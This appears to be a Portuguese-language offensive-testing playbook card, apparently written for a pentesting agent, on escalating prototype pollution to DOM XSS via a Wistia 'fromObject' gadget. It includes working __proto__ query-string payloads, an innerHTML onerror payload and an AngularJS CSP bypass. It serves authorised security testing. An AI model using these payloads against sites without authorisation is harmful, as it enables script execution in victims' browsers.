---
title: XSS — Prototype pollution para DOM XSS
tags: [xss, dom, prototype-pollution, proto, innerhtml, gadget, merge, referrer]
upstream: hexbrainai.com (HackerOne #986386 HackerOne/Wistia)
---

# XSS — prototype pollution para DOM XSS

> Prototype pollution (PP) sozinha é "só" um bug de lógica. Ela vira **DOM XSS**
> quando uma biblioteca constrói elementos a partir de um objeto (`fromObject`,
> `$.extend`, merge de opções) e uma chave poluída como `innerHTML`/`src`/`href`
> chega ao DOM. Combinada com JSONP, também **bypassa CSP**.

## Quando usar

- Parsers de querystring/referrer com merge recursivo (analytics, logging).
- APIs que fazem merge de body JSON (`PATCH`/`PUT`), `qs`, `lodash.merge`.
- Bibliotecas de UI/widgets que copiam opções para elementos.
- Você já tem HTML injection e quer um gadget para executar sob CSP.

## 1. O primitivo: poluir o prototype

Muitas libs fazem parse de querystring com merge recursivo. Teste:

```
https://ALVO/page?__proto__[chave]=valor
https://ALVO/page?constructor[prototype][chave]=valor
https://ALVO/page?__proto__.chave=valor
```

Verificação (console):

```js
Object.prototype.chave   // deve retornar "valor"
```

Se a lib parseia `location.href` e `document.referrer`, o **referrer** também é
vetor: force a vítima a chegar de `https://ALVO/?__proto__[...]`.

## 2. O gadget: `fromObject`/merge → elemento

No Wistia:

```js
this.chrome = r.elem.fromObject({
  id: r.seqId('wistia_chrome_'),
  class: 'w-chrome',
  style: r.generate.relativeBlockCss(),
  tabindex: -1
});
```

`fromObject` itera as chaves do objeto e aplica no elemento. Se
`Object.prototype.innerHTML` existe, ele também é iterado:

```
?__proto__[innerHTML]=<img src=x onerror=alert(93471)>
```

O elemento nasce com seu HTML e é inserido no DOM → execução.

### Chaves-gadget para procurar

`innerHTML`, `outerHTML`, `src`, `href`, `srcdoc`, `onerror`, `onload`,
`onclick`, `style`, `data-*` (quando algum código lê esse `data-*`).

## 3. PP → bypass de CSP

O `innerHTML` injetado é bloqueado pela CSP para `<script>` inline. O bypass usa
um domínio permitido para carregar Angular e executar via template:

```html
<script src="//code.angularjs.org/1.8.0/angular.js"></script>
<div ng-app>
  <img src="/" ng-on-error="$event.srcElement.ownerDocument.defaultView.alert($event.srcElement.ownerDocument.domain)">
</div>
```

Ver gadgets e rotas de CSP em `xss-csp-gadgets`.

## 4. Onde procurar

- Parsers de querystring customizados; `qs`, `deepmerge`, `lodash.merge`,
  `$.extend(true, ...)`.
- Bibliotecas de analytics/log (Wistia, Segment) que fazem parse de URL/referrer.
- `JSON.parse` + merge recursivo de body em APIs.
- Frameworks de template que fazem `Object.assign` de opções de componente.

## Evidência mínima (`record_finding`)

- `evidence`: `Object.prototype.chave` populado (print/console) **e** o gadget
  que consome a chave.
- `control_evidence`: a mesma URL sem `__proto__`, mostrando o prototype limpo.
- `impact`: se virou execução, o sink (innerHTML/`fromObject`); se só PP, registre
  como bug de lógica com potencial (não como XSS).

## Cobertura (`record_coverage`)

- `primitivo` — `__proto__`/`constructor` poluem?
- `fonte` — URL, referrer ou body JSON?
- `gadget` — qual `fromObject`/merge consome a chave?
- `sink` — `innerHTML`/`src`/`href` alcançado?

## Falsos positivos e kill signals

- `?__proto__[x]=1` refletido mas `Object.prototype.x` continua `undefined` →
  parser não faz merge recursivo.
- Poluição some após reload (só afeta a página atual) → impacto limitado; ainda
  vale se o gadget roda na mesma navegação.
- `innerHTML` setado mas a CSP bloqueia e não há gadget → sem execução.
- Biblioteca já corrigida (bloqueia `__proto__`/`constructor`).

## Orçamento e parada

- Confirme o primitivo (1 requisição + console) antes de caçar gadget.
- Sem gadget consumindo a chave, registre como PP (lógica), não force XSS.
- Se o CSP é `strict-dynamic` + nonce forte, o gadget de `innerHTML` não executa;
  registre a limitação.
